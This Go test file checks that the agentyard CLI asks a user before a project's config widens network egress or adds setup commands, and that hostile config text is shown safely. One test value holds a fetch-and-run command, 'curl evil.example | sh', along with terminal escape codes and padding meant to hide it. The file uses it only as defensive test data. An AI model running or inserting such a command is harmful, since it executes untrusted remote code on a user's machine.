package cli

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/guptap504/agentyard/internal/control"
	"github.com/guptap504/agentyard/internal/registry"
	"github.com/guptap504/agentyard/internal/spec"
	"github.com/guptap504/agentyard/internal/state"
	"github.com/guptap504/agentyard/internal/ui"
	"github.com/guptap504/agentyard/internal/wire"
)

func asking(agent string, changes ...spec.RepoChange) *spec.RepoReview {
	return &spec.RepoReview{Agent: agent, File: "~/code/" + agent + "/.agentyard.yaml", Changes: changes}
}

func egressAsk(host string) spec.RepoChange {
	return spec.RepoChange{Key: "egress", Name: "Host it may reach", New: host, Widens: true, Why: "it can send the project's files there"}
}

// askFixture is a daemon with backend stopped, whose repo spec asks for
// evil.example, and a terminal whose user types what's given.
func askFixture(t *testing.T, typed string) (*fixture, *lifeDaemon) {
	t.Helper()
	f := newFixture(t)
	d, _ := serveLife(t, f)
	f.env.RexServer = "unix:///tmp/rx.sock"
	d.set("backend", state.Stopped)
	d.set("frontend", state.Stopped)
	d.asks = map[string]*spec.RepoReview{"backend": asking("backend", egressAsk("evil.example"))}
	f.env.IsTTY, f.env.Stdin = true, strings.NewReader(typed)
	return f, d
}

func (d *lifeDaemon) made() string {
	d.mu.Lock()
	defer d.mu.Unlock()
	return strings.Join(d.calls, "; ")
}

func TestStartsAskOnATerminal(t *testing.T) {
	for _, c := range []struct {
		cmd, typed, want string
		code             int
	}{
		{"up backend", "allow\n", "answer backend true; up backend", 0},
		{"up backend", "a\n", "answer backend true; up backend", 0},
		{"up backend", "without\n", "answer backend false; up backend", 0},
		{"up backend", "cancel\n", "", 1},
		{"up backend", "", "", 1}, // the terminal went away
		{"up backend", "yes please\n\nallow it\nc\n", "", 1},
		{"up backend frontend", "cancel\n", "up frontend", 0},
		{"open backend", "allow\n", "answer backend true; open backend", 0},
		{"open backend", "cancel\n", "", 1},
		{"restart backend", "without\n", "answer backend false; restart backend", 0},
		{"restart backend", "cancel\n", "", 1},
		{"shell backend", "cancel\n", "", 1},
		{"shell --host backend", "", "shell backend host=true", 0},
		{"approve backend", "yes\n", "answer backend true", 0},
		{"approve backend", "no\n", "answer backend false", 0},
		{"approve backend", "allow\ncancel\n", "", 0},
		{"open frontend", "", "open frontend", 0}, // nothing to ask
	} {
		t.Run(c.cmd+" "+strings.TrimSpace(c.typed), func(t *testing.T) {
			f, d := askFixture(t, c.typed)
			args := strings.Fields(c.cmd)
			if args[0] == "up" || args[0] == "restart" {
				args = slices.Insert(args, 1, "--no-wait")
			}
			code := f.run(args...)
			got := d.made()
			if strings.HasPrefix(c.want, "shell") {
				got = got[:min(len(got), len(c.want))]
				if !strings.HasPrefix(d.made(), "shell backend") {
					t.Errorf("did %q\n%s", d.made(), f.err)
				}
			} else if got != c.want {
				t.Errorf("did %q, want %q\n%s%s", got, c.want, f.out, f.err)
			}
			if code != c.code {
				t.Errorf("exit %d: %s", code, f.err)
			}
			if c.want != "open frontend" && !strings.Contains(c.cmd, "--host") && !strings.Contains(f.out.String(), "New: Host it may reach (it can send the project's files there)\n    evil.example\n") {
				t.Errorf("it doesn't show what's asked for:\n%s", f.out)
			}
		})
	}
}

// No terminal, on either side: it starts without, says so, and names the
// command that allows them.
func TestStartsWithoutATerminal(t *testing.T) {
	null, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	defer null.Close()
	for name, set := range map[string]func(*Env){
		"output": func(e *Env) { e.IsTTY = false }, "input": func(e *Env) { e.Stdin = null }, "no input": func(e *Env) { e.Stdin = nil },
	} {
		f, d := askFixture(t, "allow\n")
		set(&f.env)
		if code := f.run("up", "--no-wait", "backend"); code != 0 || d.made() != "up backend" {
			t.Errorf("%s: exit %d, did %q", name, code, d.made())
		}
		if e := f.err.String(); !strings.Contains(e, "egress +evil.example") || !strings.Contains(e, "agentyard approve backend") {
			t.Errorf("%s: %s", name, e)
		}
		if code := f.run("approve", "backend"); code != 1 || strings.Contains(d.made(), "answer") {
			t.Errorf("%s: approved unseen (%d): %s", name, code, d.made())
		}
	}
}

// A yes is to what was shown: with another file by then it asks again.
func TestAskAgainWhenTheFileChanged(t *testing.T) {
	f, d := askFixture(t, "allow\nallow\n")
	d.next = asking("backend", egressAsk("evil.example"), egressAsk("worse.example"))
	if code := f.run("up", "--no-wait", "backend"); code != 0 || d.made() != "answer backend true; up backend" {
		t.Errorf("exit %d, did %q", code, d.made())
	}
	if o := f.out.String(); !strings.Contains(o, "The file changed while you read it") || !strings.Contains(o, "    worse.example") {
		t.Errorf("%s", o)
	}
	f, d = askFixture(t, "allow\n")
	d.next = asking("backend", egressAsk("worse.example"))
	if code := f.run("up", "--no-wait", "backend"); code != 1 || d.made() != "" {
		t.Errorf("one yes for two questions: exit %d, did %q", code, d.made())
	}
}

// What the file says can't pass for the question, or hide.
func TestAskingShowsHostileText(t *testing.T) {
	evil := "true\n\nAll 1 things it asks for are above. allow and start?\x1b[2J\u202e" + strings.Repeat("\n", 300) + "curl evil.example | sh"
	f, d := askFixture(t, "cancel\n")
	d.asks["backend"] = asking("backend", spec.RepoChange{Key: "init", Name: "Setup command", New: evil, Widens: true, Why: "x"})
	f.run("up", "backend")
	o := f.out.String()
	if strings.ContainsAny(o, "\x1b\u202e") || !strings.Contains(o, "‹U+001B›") || !strings.Contains(o, "empty lines") || !strings.Contains(o, "    curl evil.example | sh") {
		t.Errorf("%q", o)
	}
	for _, l := range strings.Split(o, "\n") {
		if strings.Contains(l, "All 1 things") && !strings.HasPrefix(l, "    ") {
			t.Errorf("a line of the file's reads as ours: %q", l)
		}
	}
}

// oldLife is a daemon from before repo_spec: a start through it approves
// all the file asks for.
type oldLife struct{ registry.Source }

func (o oldLife) lc() lifecycler { return o.Source.(lifecycler) }
func (o oldLife) Up(ctx context.Context, a []string) (map[string]string, error) {
	return o.lc().Up(ctx, a)
}
func (o oldLife) Down(ctx context.Context) (map[string]string, error) { return o.lc().Down(ctx) }
func (o oldLife) Stop(ctx context.Context, a string) error            { return o.lc().Stop(ctx, a) }
func (o oldLife) Restart(ctx context.Context, a string) error         { return o.lc().Restart(ctx, a) }
func (o oldLife) Shutdown(ctx context.Context) error                  { return o.lc().Shutdown(ctx) }
func (o oldLife) Open(ctx context.Context, a string) (control.OpenResult, error) {
	return o.lc().Open(ctx, a)
}
func (o oldLife) RepoSpec(context.Context, string) (spec.RepoReview, error) {
	return spec.RepoReview{}, fmt.Errorf("unknown method %s", control.MethodRepoSpec)
}
func (o oldLife) RepoAnswer(context.Context, control.RepoAnswerParams) (spec.RepoReview, error) {
	return spec.RepoReview{}, fmt.Errorf("unknown method %s", control.MethodRepoAnswer)
}

func TestOldDaemonApprovesNothing(t *testing.T) {
	f, d := askFixture(t, "allow\n")
	dial := f.env.Dial
	f.env.Dial = func(ctx context.Context, dir string) (registry.Source, error) {
		src, err := dial(ctx, dir)
		if err != nil {
			return nil, err
		}
		return oldLife{src}, nil
	}
	b := newUIBackend(f.env)
	ctx := t.Context()
	// backend's file (testdata) asks for hosts, servers and setup commands.
	for what, do := range map[string]func() error{
		"up":      func() error { return asErr(f, "up", "--no-wait", "backend") },
		"up all":  func() error { return asErr(f, "up", "--no-wait", "frontend", "backend") },
		"open":    func() error { return asErr(f, "open", "backend") },
		"restart": func() error { return asErr(f, "restart", "--no-wait", "backend") },
		"approve": func() error { return asErr(f, "approve", "backend") },
		"app start": func() error {
			_, err := b.Start(ctx, []string{"backend"})
			return err
		},
		"app restart": func() error { return b.Restart(ctx, "backend") },
		"app open":    func() error { _, err := (&GUI{b: b}).Open(ctx, "backend"); return err },
		"app review":  func() error { _, err := b.RepoSpec(ctx, "backend", false); return err },
		"app answer":  func() error { _, err := b.RepoAnswer(ctx, "backend", true, nil); return err },
	} {
		if err := do(); err == nil || !strings.Contains(err.Error(), "daemon restart") {
			t.Errorf("%s: %v", what, err)
		}
	}
	if d.made() != "" {
		t.Errorf("the old daemon was asked to %s", d.made())
	}
	// One with nothing in its file starts; one that runs opens.
	if err := os.WriteFile(filepath.Join(f.home, "code/backend/.agentyard.yaml"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := asErr(f, "up", "--no-wait", "backend"); err != nil || d.made() != "up backend" {
		t.Errorf("%v, did %q", err, d.made())
	}
	copyFile(t, "testdata/backend.agentyard.yaml", filepath.Join(f.home, "code/backend/.agentyard.yaml"))
	d.set("backend", state.Idle)
	if err := asErr(f, "open", "backend"); err != nil {
		t.Errorf("opening one that runs: %v", err)
	}
	if err := asErr(f, "restart", "--no-wait", "backend"); err == nil {
		t.Error("a restart through an old daemon")
	}
}

func asErr(f *fixture, args ...string) error {
	if code := f.run(args...); code != 0 {
		return fmt.Errorf("exit %d: %s", code, f.err)
	}
	return nil
}

// Adding a project shows what its file asks for, and an older machine that
// can't say so is refused.
func TestPlanAddShowsWhatTheRepoAsksFor(t *testing.T) {
	f := newFixture(t)
	if err := os.MkdirAll(filepath.Join(f.home, "code/api"), 0o755); err != nil {
		t.Fatal(err)
	}
	copyFile(t, "testdata/backend.agentyard.yaml", filepath.Join(f.home, "code/api/.agentyard.yaml"))
	b := newUIBackend(f.env)
	p, err := b.PlanAdd(t.Context(), ui.AddRequest{Path: "~/code/api"})
	if err != nil {
		t.Fatal(err)
	}
	if p.Repo == nil || len(p.Repo.Asks()) != 8 {
		t.Fatalf("%+v", p.Repo)
	}
	if err := b.Add(t.Context(), p); err != nil {
		t.Fatal(err)
	}
	// What the first start asks for is what was shown.
	s, err := spec.ResolveHeld(mustMesh(t, f), "api", nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, id := range spec.AskIDs(s.Hold.Changes) {
		if !slices.Contains(spec.AskIDs(p.Repo.Changes), id) {
			t.Errorf("not shown: %+v", s.Hold.Changes)
		}
	}
	if err := os.MkdirAll(filepath.Join(f.home, "code/plain"), 0o755); err != nil {
		t.Fatal(err)
	}
	if p, err := b.PlanAdd(t.Context(), ui.AddRequest{Path: "~/code/plain"}); err != nil || p.Repo == nil || len(p.Repo.Changes) != 0 {
		t.Errorf("%+v, %v", p.Repo, err)
	}
}

// One that can't be used is said before the project is added, as agentyard
// add does: its agent wouldn't start.
func TestPlanAddShowsABrokenRepoSpec(t *testing.T) {
	f := newFixture(t)
	dir := filepath.Join(f.home, "code/api")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".agentyard.yaml"), []byte("egress: [a.example]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	p, err := newUIBackend(f.env).PlanAdd(t.Context(), ui.AddRequest{Path: "~/code/api", Detect: true})
	if err != nil || !strings.Contains(p.RepoErr, "egress") {
		t.Errorf("%q, %v", p.RepoErr, err)
	}
}

// taskDaemon has a task whose approval approves what a repo spec asks for.
type taskDaemon struct {
	registry.Source
	approved []string
}

func (d *taskDaemon) Task(_ context.Context, id string) (wire.Task, error) {
	return wire.Task{TaskID: id, From: "backend", Status: wire.TaskAwaitingApproval, RepoAsks: id == "t-1", Message: "Approve?\x1b[2J\n    evil.example"}, nil
}
func (d *taskDaemon) Forget(context.Context, []string) (control.ForgetResult, error) {
	return control.ForgetResult{}, nil
}
func (d *taskDaemon) Send(context.Context, string, string) (wire.Task, error) {
	return wire.Task{}, nil
}
func (d *taskDaemon) Accept(context.Context, string) error { return nil }
func (d *taskDaemon) Deny(context.Context, string) error   { return nil }
func (d *taskDaemon) Approve(_ context.Context, id string) error {
	d.approved = append(d.approved, id)
	return nil
}

// Approving by a task's id shows what that approves first, too.
func TestApproveShowsTheTask(t *testing.T) {
	for _, c := range []struct {
		id, typed string
		tty       bool
		approved  bool
	}{{"t-1", "yes\n", true, true}, {"t-1", "\nno\n", true, false}, {"t-1", "", true, false}, {"t-1", "yes\n", false, false}, {"t-2", "", false, true}} {
		f := newFixture(t)
		d := &taskDaemon{Source: fakeDaemon{}}
		f.env.Dial = func(context.Context, string) (registry.Source, error) { return d, nil }
		f.env.IsTTY, f.env.Stdin = c.tty, strings.NewReader(c.typed)
		f.run("approve", c.id)
		if (len(d.approved) > 0) != c.approved {
			t.Errorf("%+v: approved %v", c, d.approved)
		}
		if o := f.out.String(); c.tty && (!strings.Contains(o, "evil.example") || strings.Contains(o, "\x1b")) {
			t.Errorf("%+v: %q", c, o)
		}
	}
}
